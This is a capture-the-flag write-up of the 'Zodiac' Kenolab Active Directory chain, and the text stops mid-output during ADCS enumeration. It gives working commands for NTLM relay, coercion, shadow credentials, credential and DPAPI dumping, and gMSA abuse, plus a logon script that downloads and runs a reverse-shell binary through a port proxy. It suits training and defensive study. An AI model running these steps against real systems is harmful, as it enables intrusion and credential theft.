---
layout: post
title: Kenolab Zodiac - Hard
date: 2026-12-4
categories: [Kenolab, Chain]
tags: [Kenolab, Chain, CSPT, SSRF, gMSA, ESC16, ESC7, ESC6, Shadowcreds, DPAPI, scriptPath]
author: Ethicxz
image: images/zodiac.png
description: Kenolab Chain Zodiac by Ethicxz
---

This lab is a chain, it was made by me for [Kenolab](https://www.kenolab.eu) - I hope you'll like it and don't hesitate to join the Discord to stay updated on upcoming events.

# Before Starting

```bash
Me > 10.200.0.6
Target > 10.253.16.5, 10.253.16.6

```
<div style="
  background-color: #0d1117;
  border: 1px solid #1f6feb;
  border-radius: 6px;
  padding: 16px;
  color: #c9d1d9;
  margin: 1.5em 0;
  font-family: system-ui, sans-serif;
">
  <p style="margin: 0 0 1em; font-weight: 600; color: #58a6ff;">
    <span style="margin-right: 6px;">ℹ️</span>Note
  </p>
  <p style="margin: 0 0 1em;">Assumed Breach - You start this mission with a set of credentials :</p>

  <pre style="
    background-color: #161b22;
    padding: 12px;
    border-radius: 6px;
    overflow-x: auto;
    margin: 0;
  "><code style="color: #c9d1d9;">kenopentest:KenoGoat123!
</code></pre>
</div>

## User 

### Unlock a zip with bkcrack 

```bash
nxc smb hosts.txt -u 'kenopentest' -p 'KenoGoat123!'

SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [+] zodiac.keno\kenopentest:KenoGoat123!
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\kenopentest:KenoGoat123!
```

Both machines can be accessed - if we check the SMB shares, we can see this :

```bash
nxc smb hosts.txt -u 'kenopentest' -p 'KenoGoat123!' --shares

SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\kenopentest:KenoGoat123!
SMB         10.253.16.5     445    DC01             [+] zodiac.keno\kenopentest:KenoGoat123!
SMB         10.253.16.6     445    WEB01            [*] Enumerated shares
SMB         10.253.16.6     445    WEB01            Share           Permissions     Remark
SMB         10.253.16.6     445    WEB01            -----           -----------     ------
SMB         10.253.16.6     445    WEB01            ADMIN$                          Remote Admin
SMB         10.253.16.6     445    WEB01            C$                              Default share
SMB         10.253.16.6     445    WEB01            IPC$            READ            Remote IPC
SMB         10.253.16.5     445    DC01             [*] Enumerated shares
SMB         10.253.16.5     445    DC01             Share           Permissions     Remark
SMB         10.253.16.5     445    DC01             -----           -----------     ------
SMB         10.253.16.5     445    DC01             ADMIN$                          Remote Admin
SMB         10.253.16.5     445    DC01             C$                              Default share
SMB         10.253.16.5     445    DC01             Finance         READ
SMB         10.253.16.5     445    DC01             IPC$            READ            Remote IPC
SMB         10.253.16.5     445    DC01             NETLOGON        READ            Logon server share
SMB         10.253.16.5     445    DC01             SYSVOL          READ            Logon server share
```

```bash
smbclient.py "zodiac.keno"/"kenopentest":'KenoGoat123!'@"10.253.16.5"

Type help for list of commands
# use finance
# cd archive
# ls
drw-rw-rw-          0  Mon Nov  9 20:29:34 2026 .
drw-rw-rw-          0  Mon Nov  9 20:29:34 2026 ..
-rw-rw-rw-     456624  Mon Nov  9 20:29:34 2026 Finance Archive 2026.zip
# get Finance Archive 2026.zip
```

But unfortunately, the .zip is protected with a password and we can't crack it

By checking encryption details, we can see this :

```bash
7z l -slt Finance\ Archive\ 2026.zip

....
Path = Zodiac Finance Brandmark.png
Folder = -
Size = 442975
Packed Size = 442987
Modified = 2026-10-01 23:07:08
Created =
Accessed =
Attributes = _ -rw-r--r--
Encrypted = +
Comment =
CRC = 112A8AAC
Method = ZipCrypto Store
Host OS = Unix
Version = 10
Volume Index = 0
.....
```
So it's encrypted with `ZipCrypto Store`, which is vulnerable to a KPA (known plaintext attack)

And this .png is in the smb share

```
# cd branding
# ls 
drw-rw-rw-          0  Mon Nov  9 20:29:34 2026 .
drw-rw-rw-          0  Mon Nov  9 20:29:34 2026 ..
-rw-rw-rw-     442975  Mon Nov  9 20:29:34 2026 Zodiac Finance Brandmark.png
```

Thanks to [this tool](https://github.com/kimci86/bkcrack), the internal state of the keystream generator can be recovered, then we we'll be able to unlock the zip

```bash
./bkcrack/build/src/cli/bkcrack -C "Finance Archive 2026.zip" -c "Zodiac Finance Brandmark.png" -p "Zodiac Finance Brandmark.png"

[14:43:33] Z reduction using 442968 bytes of known plaintext
4.4 % (19291 / 442968)
[14:43:35] Attack on 45 Z values at index 423862
Keys: 3c59436e 48eb42e0 1eaa7c70
100.0 % (45 / 45)
Found a solution. Stopping.
[14:43:36] Keys
3c59436e 48eb42e0 1eaa7c70
```
```bash
./bkcrack/build/src/cli/bkcrack -C "Finance Archive 2026.zip" -k 3c59436e 48eb42e0 1eaa7c70  -D "Finance Archive Unlocked.zip"

[14:44:02] Writing decrypted archive Finance Archive Unlocked.zip
100.0 % (4 / 4)
```
```bash
unzip Finance\ Archive\ Unlocked.zip
Archive:  Finance Archive Unlocked.zip
replace Reconciliation Notes.txt? [y]es, [n]o, [A]ll, [N]one, [r]ename: A
 extracting: Reconciliation Notes.txt
 extracting: Treasury Access.csv
 extracting: Zodiac Finance Brandmark.png
 extracting: Payment Procedure.docx
 ```
And by looking to `Treasury Access.csv`, we can find some creds : 

```
# cat Treasury\ Access.csv

System,Environment,Access Role,Named User,Sign In,Owner,Last Review,Status,Notes
Treasury Workspace,Production,Treasury Analyst,Julien Meyer,julien.meyer@zodiac.keno,Treasury Manager,2026-09-18,Active,Temporary password issued during access migration: REDACTED
Treasury Workspace,Production,Treasury Reviewer,Marie Henry,marie.henry@zodiac.keno,Treasury Manager,2026-09-18,Active,MFA enrollment confirmed
Banking Portal,Production,Payment Preparer,Julien Meyer,Individual banking profile,Treasurer,2026-09-21,Active,No shared credentials permitted
Banking Portal,Production,Payment Approver,Finance Controller,Individual banking profile,CFO,2026-09-21,Active,Dual authorization required
Fuel Hedge Register,Production,Editor,Julien Meyer,Domain authentication,Treasurer,2026-09-16,Active,Quarterly recertification
Fuel Hedge Register,Production,Reviewer,Marie Henry,Domain authentication,Treasurer,2026-09-16,Active,Read and approval rights
Cash Forecast,Production,Editor,Julien Meyer,Domain authentication,Finance Controller,2026-09-23,Active,Thirteen week forecast owner
Cash Forecast,Production,Reader,Commercial Finance,Domain group,Finance Controller,2026-09-23,Active,Read only
Payment Archive,Production,Contributor,Accounts Payable,Domain group,Finance Controller,2026-09-25,Active,Seven year retention
Payment Archive,Production,Reviewer,Treasury,Domain group,Finance Controller,2026-09-25,Active,Read and approval evidence
```
### CSPT -> SSRF -> Relay NTLM 

Theses cres are valid in the domain :

```bash
nxc smb hosts.txt -u 'julien.meyer' -p 'REDACTED'

SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [+] zodiac.keno\julien.meyer:REDACTED
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\julien.meyer:REDACTED
```
But this user have 0 rights on the domain, let's check if some website are up on `WEB01`

```
nmap -Pn -sT -p80 -vvv 10.253.16.6
PORT   STATE SERVICE REASON
80/tcp open  http    syn-ack
```

![alt text](images/websitezodiac.png)

This site doesn't interest us, we can try to find a subdomain : 

```bash
wfuzz -c -w `fzf-wordlists` -H 'Host: FUZZ.zodiac.keno' -u "http://zodiac.keno/" --hw 597

Target: http://zodiac.keno/
Total requests: 5000

=====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000000163:   401        29 L     100 W      1293 Ch     "data"
```
```bash
curl http://data.zodiac.keno

......
-equiv="Content-Type" content="text/html; charset=iso-8859-1"/>
<title>401 - Unauthorized: Access is denied due to invalid credentials.</title>
.......
<div id="header"><h1>Server Error</h1></div>
<div id="content">
 <div class="content-container"><fieldset>
  <h2>401 - Unauthorized: Access is denied due to invalid credentials.</h2>
  <h3>You do not have permission to view this directory or page using the credentials that you supplied.</h3>
......
```
If we try to login with `julien.meyer` creds 

```bash
curl --ntlm -u "julien.meyer:REDACTED" http://data.zodiac.keno

<!DOCTYPE html>
<html lang="en">
<head><meta charset="utf-8" /><meta http-equiv="X-UA-Compatible" content="IE=edge" /><title>
	Zodiac Data
</title><meta content="width=device-width, initial-scale=1, maximum-scale=1, user-scalable=no" name="viewport" /><link rel="icon" type="image/png" href="/assets/images/zodiaclogo.png" /><link rel="stylesheet" href="/assets/css/bootstrap.min.css" /><link rel="stylesheet" href="/assets/css/fontawesome.min.css" /><link rel="stylesheet" href="/assets/css/ionicons.min.css" /><link rel="stylesheet" href="/assets/css/adminlte.min.css" /><link rel="stylesheet" href="/assets/css/zodiac.css" /></head>
<body class="hold-transition skin-zodiac sidebar-mini">
<div class="wrapper">
  <header class="main-header">
    <a href="/" class="logo"><span class="logo-mini">ZD</span><span class="logo-lg"><img src="/assets/images/zodiaclogo.png" alt="Zodiac"> <b>Data</b></span></a>
    <nav class="navbar navbar-static-top">
........
```

It works ! Ok let's go on the website

There is a lot of features but, two features will be of particular interest to us

One that allows an SSRF and another that makes it possible to retrieve internal documents

![alt text](images/simplessrf.png)

This request allow us to perform an SSRF

![alt text](images/quartelyjson.png)

And this one, if no parameters are provided, it returns a .json file - which can also be accessed by name but no path traversal is possible

The issue is that the SSRF comes without credentials, it's just a simple GET request with nothing else, it's not really usefull

```bash
ntlmrelayx.py -t ldaps://10.253.16.5 --http-port 8000 --no-dump

curl --path-as-is --ntlm -u 'julien.meyer:REDACTED' 'http://data.zodiac.keno/api/preview.ashx?source=http://10.200.0.6:8000/a'
```
![alt text](images/ntlmrelayxwocreds.png)

But, there's a feature that fetches a .json file internally - this means that the request almost certainly includes credentials

We therefore need to find a way to perform SSRF starting from the internal query

We could therefore try a `CSPT (Client Side Path Traversal)`,  we start with an internal request then step back one level in the `API` and invoke the request that triggers the SSRF

The application believing it is making a legitimate internal request, attaches the credentials of the account managing the web service and then executes the request which is directed back to us

The payload will be something like that

```bash
ntlmrelayx.py -t ldaps://10.253.16.5 --http-port 8000 --no-dump

curl --path-as-is --ntlm -u 'julien.meyer:REDACTED' 'http://data.zodiac.keno/api/reset.ashx?asset=../preview.ashx?source=http://10.200.0.6:8000/a'
```

![alt text](images/cspt_to_ssrf.png)

![alt text](gif/oh-yeah-oh-hell-yeah.gif)

Ok nice ! 

But what we can do with this account ? 

### WebDav to LDAP

This account is the only one that can add DNS records and after some enumerations we can find this : 

```bash
nxc smb hosts.txt -u 'julien.meyer' -p 'REDACTED' -M webdav

SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\julien.meyer:REDACTED
WEBDAV      10.253.16.6     445    WEB01            WebClient Service enabled on: 10.253.16.6
SMB         10.253.16.5     445    DC01             [+] zodiac.keno\julien.meyer:REDACTED
```
The webclient service is running on WEB01 and we can add DNS records - We could simply try to set up a WebDAV to LDAP relay to compromise WEB01 ! 

Ok let's try : 

```bash
ntlmrelayx.py -t ldaps://10.253.16.5 --http-port 8000 --no-dump --add-dns-record 'WIN-LAOZDCXA2SI' '10.200.0.6'

Responder.py -I KENOLAB11281321
```
```bash
curl --path-as-is --ntlm -u 'julien.meyer:REDACTED' 'http://data.zodiac.keno/api/reset.ashx?asset=../preview.ashx?source=http://10.200.0.6:8000/a'
```
![alt text](images/addrecorddnsresponder.png)

And now we can coerce

```bash
ntlmrelayx.py -t ldaps://10.253.16.5 --http-port 8000 --shadow-credentials --shadow-target 'WEB01$' --no-dump

petitpotam.py -d zodiac.keno -u kenopentest -p 'KenoGoat123!' 'WIN-LAOZDCXA2SI@8000/randomfile.txt' 10.253.16.6 -pipe all
```
![alt text](images/shadowcredsnorights.png)

But we are getting this error

We cannot use RBCD either as no one is able to add a machine and `SPN less RBCD` would not work here due to the `encryptionType` of the user accounts

Let's check why we have this error

```bash
bloodyAD -H 10.253.16.5 --host 10.253.16.5 -d zodiac.keno -u kenopentest -p 'KenoGoat123!' get object 'WEB01$'

.......
msDS-KeyCredentialLink.KeyID: 16b717d5ced0b2950010dbe253900a5b7baa2446ac833e845d92c800aa4bff97
msDS-KeyCredentialLink.KeyHash: e927455b27f57d751eb81fb3d8f7fb707b2b42ef67ebf666b1df0f58c117ab18
msDS-KeyCredentialLink.KeyMaterial: 52534.....22831
msDS-KeyCredentialLink.KeyUsage: 01
msDS-KeyCredentialLink.KeySource: 00
msDS-KeyCredentialLink.DeviceId: 2a10c5f43ad6fb9644552a8379e9b8c0
msDS-KeyCredentialLink.CustomKeyInformation: 0100
msDS-KeyCredentialLink.KeyApproximateLastLogonTimeStamp: e73dda5951fedc01
msDS-KeyCredentialLink.KeyCreationTime: e73dda5951fedc01
msDS-SupportedEncryptionTypes: 28
```

In short, `ntlmrelayx` is lying to us by saying we don't have the rights - it's simply that a public key is already set up on `WEB01` - We therefore need to remove this key and then add our own.

Ok let's do it !

```bash
python3 ntlmrelayx.py -t ldaps://10.253.16.5 --http-port 8000 -i --no-dump

petitpotam.py -d zodiac.keno -u kenopentest -p 'KenoGoat123!' 'WIN-LAOZDCXA2SI@8000/randomfile.txt' 10.253.16.6 -pipe all
```
```bash
# clear_shadow_creds WEB01$
Found Target DN: CN=WEB01,CN=Computers,DC=zodiac,DC=keno
Target SID: S-1-5-21-175356196-1599867514-1195351626-1105

Found 1 existing KeyCredential(s)
Shadow credentials cleared successfully!

# set_shadow_creds WEB01$
Found Target DN: CN=WEB01,CN=Computers,DC=zodiac,DC=keno
Target SID: S-1-5-21-175356196-1599867514-1195351626-1105

Found 0 existing KeyCredential(s)
KeyCredential generated with DeviceID: a5cf3e7f-099f-46a3-b9f3-8e82f3e7f696
Shadow credentials successfully added!
Saved PFX (#PKCS12) certificate & key at path: Ivhf0oMN.pfx
Must be used with password: Ymu9RnSiry45XtEvOCjo
```

![alt text](images/shadowcredsweb01.png)

![alt text](gif/catoncouch.gif)

```bash
nxc smb 10.253.16.6 -u 'web01$' -H 'c15...c4'

SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\web01$:c15...c4
```
Ok nice

### Dump WEB01$

Now that we are `WEB01$`, a machine account can always ask for a ticket to itself on behalf of any user even with no delegation configured

Let's get a ticket for administrator to WEB01 :

```bash
export KRB5CCNAME=web01.ccache

getST.py -spn 'cifs/WEB01.zodiac.keno' -impersonate 'administrator' -self -k -no-pass 'zodiac.keno/WEB01$' -dc-ip 10.253.16.5

[*] Impersonating administrator
[*] When doing S4U2self only, argument -spn is ignored
[*] Requesting S4U2self
[*] Saving ticket in administrator@WEB01$@ZODIAC.KENO.ccache

export KRB5CCNAME=administrator@WEB01\$@ZODIAC.KENO.ccache

nxc smb 10.253.16.6 --use-kcache --kdcHost 10.253.16.5

SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\administrator from ccache (admin)
```
Ok nice, let's dump everything 

```bash
nxc smb 10.253.16.6 --use-kcache --kdcHost 10.253.16.5 --sam --lsa --dpapi

SMB         10.253.16.6     445    WEB01            [*] Windows Server 2022 Build 20348 x64 (name:WEB01) (domain:zodiac.keno) (signing:False) (SMBv1:None)
SMB         10.253.16.6     445    WEB01            [+] zodiac.keno\administrator from ccache (admin)
SMB         10.253.16.6     445    WEB01            [*] Dumping SAM hashes
SMB         10.253.16.6     445    WEB01            Administrator:500:aad3b435b51404eeaad3b435b51404ee:eac...00:::
SMB         10.253.16.6     445    WEB01            Guest:501:aad3b435b51404eeaad3b435b51404ee:31d...c0:::
SMB         10.253.16.6     445    WEB01            DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:31...c0:::
SMB         10.253.16.6     445    WEB01            WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:62...553:::
SMB         10.253.16.6     445    WEB01            [+] Added 4 SAM hashes to the database
SMB         10.253.16.6     445    WEB01            [*] Dumping LSA secrets
SMB         10.253.16.6     445    WEB01            ZODIAC.KENO/hugo.perrin:$DCC2$10240#hugo.perrin#5d6a010c5f935de2479be79b4155d291: (2026-09-29 19:29:18)
SMB         10.253.16.6     445    WEB01            ZODIAC.KENO/svc_winrm:$DCC2$10240#svc_winrm#df45bc69fa1ed32e16d6fc0e9b620359: (2026-09-29 19:53:35)
SMB         10.253.16.6     445    WEB01            zodiac\WEB01$:aes256-cts-hmac-sha1-96:f8e2...ede
SMB         10.253.16.6     445    WEB01            zodiac\WEB01$:aes128-cts-hmac-sha1-96:2f..8cc
SMB         10.253.16.6     445    WEB01            zodiac\WEB01$:des-cbc-md5:c4582a15f879dc13
SMB         10.253.16.6     445    WEB01            zodiac\WEB01$:plain_password_hex:b5d4...6f5ab
SMB         10.253.16.6     445    WEB01            zodiac\WEB01$:aad3b435b51404eeaad3b435b51404ee:c15...c4:::
SMB         10.253.16.6     445    WEB01            ZODIAC.KENO\svc_winrm:REDACTED
SMB         10.253.16.6     445    WEB01            dpapi_machinekey:0x22...90615
dpapi_userkey:0x28096d9c472bc45ec7073191e556f32f84de947b
SMB         10.253.16.6     445    WEB01            [+] Dumped 9 LSA secrets to /root/.nxc/logs/lsa/WEB01_10.253.16.6_2026-11-28_210102.secrets and /root/.nxc/logs/lsa/WEB01_10.253.16.6_2026-11-28_210102.cached
SMB         10.253.16.6     445    WEB01            [*] Collecting DPAPI masterkeys, grab a coffee and be patient...
SMB         10.253.16.6     445    WEB01            [+] Got 8 decrypted masterkeys. Looting secrets...
SMB         10.253.16.6     445    WEB01            [SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{8D1D607D-BE42-4674-A2A3-8BB58CFF0FFB} - zodiac\hugo.perrin:REDACTED
SMB         10.253.16.6     445    WEB01            [SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{CBCDB389-E93A-44E2-AAB6-D9E1A15EABF8} - zodiac\svc_winrm:REDACTED
```

## Root 

```bash
nxc smb 10.253.16.5 -u 'hugo.perrin' -p 'REDACTED'

SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [+] zodiac.keno\hugo.perrin:REDACTED

nxc smb 10.253.16.5 -u 'svc_winrm' -p 'REDACTED'

SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [-] zodiac.keno\svc_winrm:REDACTED STATUS_ACCOUNT_DISABLED
```
Ok so both users are valid but `svc_winrm` is disabled and spoiler alter : we can't enable it

### ScriptPath abuse w/ firewalling

But there is something interesting, `hugo.perrin` is in `Workplace Support` group

```bash
nxc ldap 10.253.16.5 -u 'hugo.perrin' -p 'REDACTED' --groups 'workplace support'

LDAP        10.253.16.5     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:zodiac.keno) (signing:None) (channel binding:Never)
LDAP        10.253.16.5     389    DC01             [+] zodiac.keno\hugo.perrin:REDACTED
LDAP        10.253.16.5     389    DC01             hugo.perrin
```

And after some enumeration, it becomes clear that this group,  specifically `hugo.perrin`, has the right to write to the `scriptpath` attribute of the users. 

We also discover that the account `kevin.delly` is logged into the machine and connects frequently

```bash
bloodyAD --host 10.253.16.5 -d zodiac.keno -u hugo.perrin -p 'REDACTED' -s get object kevin.delly

lastLogon: 2026-11-28
```
![alt text](gif/XUXCmSL9.gif)

One can therefore attempt to replace the `scriptpath` by trying to write to a `sysvol` share

```bash
smbclient.py "zodiac.keno"/"hugo.perrin":'REDACTED'@"10.253.16.5"

Type help for list of commands
# use sysvol
ls# ls
drw-rw-rw-          0  Tue Jun 16 20:05:37 2026 .
drw-rw-rw-          0  Tue Jun 16 20:05:37 2026 ..
drw-rw-rw-          0  Tue Jun 16 20:05:37 2026 zodiac.keno
# cd zodiac.keno/scripts
# ls
drw-rw-rw-          0  Tue Sep 29 22:29:22 2026 .
drw-rw-rw-          0  Tue Jun 16 20:06:58 2026 ..
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 A32FF3AEAA23
# cd A32FF3AEAA23
# ls
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 .
drw-rw-rw-          0  Tue Sep 29 22:29:22 2026 ..
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 0885C056464F
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 2BCADBB3F669
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 36FCC1599FFA
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 3F54C55F818E
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 432D5F649E83
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 5088C0D52774
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 55B062A8E279
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 583845DFA326
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 5CA1CFDB1D10
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 6E6ADFC3E25D
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 A4804AC70454
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 B70847037265
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 BB0C883B3983
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 CEDE59957B9A
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 D05FAEE121DC
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 D40A1F99C36B
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 D5FD36608C1A
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 DCC4B0CCAD73
# tree
/zodiac.keno/scripts/A32FF3AEAA23/6E6ADFC3E25D/4B9A1C7D2E60
Finished - 19 files and folders
# ls /zodiac.keno/scripts/A32FF3AEAA23/6E6ADFC3E25D/4B9A1C7D2E60
drw-rw-rw-          0  Mon Nov  2 15:59:11 2026 4B9A1C7D2E60
```
Here we can see that all the folders were last modified on October 4th, while only one subfolder was modified in November - this could also provide us with a hint

To save time, i won't go into detail about every test performed -  however, after some tests, it became clear that the DC cannot reach us directly. 

We must therefore go through `WEB01` by proxying all incoming traffic from `WEB01` to our machine - This will allow us to obtain a reverse shell as the user `kevin.delly` once that user connects to the DC

We can do it with `netsh` since we are admin on `WEB01`

```bash
evil-winrm-py --ip "10.253.16.6" --user "administrator" --hash 'ea...00' --ssl

[*] Connecting to '10.253.16.6:5986' as 'administrator'
evil-winrm-py PS C:\Users\Administrator.WEB01\Documents> netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.200.0.6 connectport=4444
netsh advfirewall firewall add rule name="To me 4444" dir=in action=allow protocol=TCP localport=4444

Ok.
```
Now upload the .bat and update the `scriptPath`

```bash
# cd /zodiac.keno/scripts/A32FF3AEAA23/6E6ADFC3E25D/4B9A1C7D2E60
# ls
drw-rw-rw-          0  Mon Nov  2 15:59:11 2026 .
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 ..
# put curl.bat
```

```bash
bloodyAD --host 10.253.16.5 -d zodiac.keno -u hugo.perrin -p 'REDACTED' -s set object kevin.delly scriptPath -v 'A32FF3AEAA23\6E6ADFC3E25D\4B9A1C7D2E60\curl.bat'

[+] kevin.delly's scriptPath has been updated
```
```bash
cat curl.bat

@echo off
curl http://10.253.16.6:4444/rcat.exe -o c:\windows\tasks\rcat_10.253.16.6:4444.exe

# wait 1 min 

python3 -m http.server 4444
Serving HTTP on 0.0.0.0 port 4444 (http://0.0.0.0:4444/) ...
10.253.16.6 - - [03/Dec/2026 05:17:15] "GET /rcat.exe HTTP/1.1" 200 -
```
Then we can modify the `curl.bat` to execute the .exe

```bash
# use sysvol
# cd /zodiac.keno/scripts/A32FF3AEAA23/6E6ADFC3E25D/4B9A1C7D2E60
# ls
drw-rw-rw-          0  Thu Dec  3 05:18:13 2026 .
drw-rw-rw-          0  Sun Oct  4 18:52:22 2026 ..
-rw-rw-rw-         94  Thu Dec  3 05:18:13 2026 curl.bat
# rm curl.bat
# put curl.bat
# cat curl.bat
@echo off
c:\windows\tasks\rcat_10.253.16.6_4444.exe

# wait 1 min

nc -lvnp 4444

Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::4444
Ncat: Listening on 0.0.0.0:4444
Ncat: Connection from 10.253.16.6.
Ncat: Connection from 10.253.16.6:51039.
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

Install the latest PowerShell for new features and improvements! https://aka.ms/PSWindows

PS C:\Windows\system32> whoami
whoami
zodiac\kevin.delly
```

![alt text](images/scriptpath.png)

![alt text](gif/b99692Fc.gif)

### DPAPI w/o password 

Then after some enumerations we can find this : 

```bash
PS C:\Windows\system32> cmdkey /list

Currently stored credentials:

    Target: Domain:target=web01.zodiac.keno
    Type: Domain Password
    User: zodiac\sa_kevin
    Local machine persistence
```

Ok nice, grab everything and decrypt offline 

![alt text](images/dpapi.png)

```bash
nxc ldap 10.253.16.5 -u 'sa_kevin' -p 'REDACTED'

LDAP        10.253.16.5     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:zodiac.keno) (signing:None) (channel binding:Never)
LDAP        10.253.16.5     389    DC01             [+] zodiac.keno\sa_kevin:REDACTED
```

### Edit msDS-GroupMSAMembership

The characteristic of this account is that it cannot directly read `gMSA accounts` - it has write access to the objects that *can* read them.

We can therefore add itself to that list and subsequently read the passwords of the `gMSA accounts`

```bash
bloodyAD --host 10.253.16.5 -d zodiac.keno -u 'sa_kevin' -p 'REDACTED' set object 'zodiacGMSA$' msDS-GroupMSAMembership --raw --b64 -v 'AQAEgBQAAAAAAAAAAAAAACQAAAABAgAAAAAABSAAAAAgAgAAAgBQAAIAAAAAACQAAAAAEAEFAAAAAAAFFQAAACS5cwp6ClxfSp4/RwQCAAAAACQAEAAAAAEFAAAAAAAFFQAAACS5cwp6ClxfSp4/R30EAAA='
[+] zodiacGMSA$'s msDS-GroupMSAMembership has been updated

nxc ldap 10.253.16.5 -u 'sa_kevin' -p 'REDACTED' --gmsa

LDAP        10.253.16.5     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:zodiac.keno) (signing:None) (channel binding:Never)
LDAP        10.253.16.5     389    DC01             [+] zodiac.keno\sa_kevin:REDACTED
LDAP        10.253.16.5     389    DC01             [*] Getting GMSA Passwords
LDAP        10.253.16.5     389    DC01             Account: zodiacGMSA$          NTLM: 0f8...e5     PrincipalsAllowedToReadPassword: ['Domain Controllers', 'sa_kevin']
```

But it won't works 

```bash
nxc ldap 10.253.16.5 -u 'zodiacGMSA$' -H '0f8...e5'

LDAP        10.253.16.5     389    DC01             [*] Windows Server 2022 Build 20348 (name:DC01) (domain:zodiac.keno) (signing:None) (channel binding:Never)
LDAP        10.253.16.5     389    DC01             [-] zodiac.keno\zodiacGMSA$:0f8...e5

nxc smb 10.253.16.5 -u 'zodiacGMSA$' -H '0f8...e5'

SMB         10.253.16.5     445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         10.253.16.5     445    DC01             [-] zodiac.keno\zodiacGMSA$:0f8...e5 STATUS_ACCOUNT_RESTRICTION
```
The SMB error is helping us to understand what's going on

`RC4/NTLM` is disabled for this account, we'll use `ldeep` to grab aes keys to ask a TGT

```bash
ldeep ldap -d "zodiac.keno" -s "10.253.16.5" -u "sa_kevin" -p 'REDACTED' gmsa -t zodiacGMSA$

zodiacGMSA$:nthash:0f8...e5
zodiacGMSA$:aes128-cts-hmac-sha1-96:772...54cdc
zodiacGMSA$:aes256-cts-hmac-sha1-96:549...41
zodiacGMSA$:reader:Domain Controllers (group)
zodiacGMSA$:reader:sa_kevin

getTGT.py -dc-ip "10.253.16.5" "zodiac.keno"/"zodiacGMSA$" -aesKey '549...41'

[*] Saving ticket in zodiacGMSA$.ccache

nxc smb DC01.zodiac.keno -u 'zodiacGMSA$' --use-kcache --kdcHost 10.253.16.5

SMB         DC01.zodiac.keno 445    DC01             [*] Windows Server 2022 Build 20348 x64 (name:DC01) (domain:zodiac.keno) (signing:True) (SMBv1:None)
SMB         DC01.zodiac.keno 445    DC01             [+] ZODIAC.KENO\zodiacGMSA$ from ccache
```
Ok nice ! 

### Simple ESC7 ? NO.

For the last step, we'll go on some ADCS things.

```bash
certipy find -u 'zodiacGMSA$@zodiac.keno' -aes '549...41' -target dc01.zodiac.keno -target-ip 10.253.16.5 -dc-ip 10.253.16.5 -stdout -vulnerable
```

```console
    CA Name                             : Zodiac-DC01-CA
    User Specified SAN                  : Disabled
    ...
        ManageCa                        : ... ZODIAC.KENO\zodiacGMSA
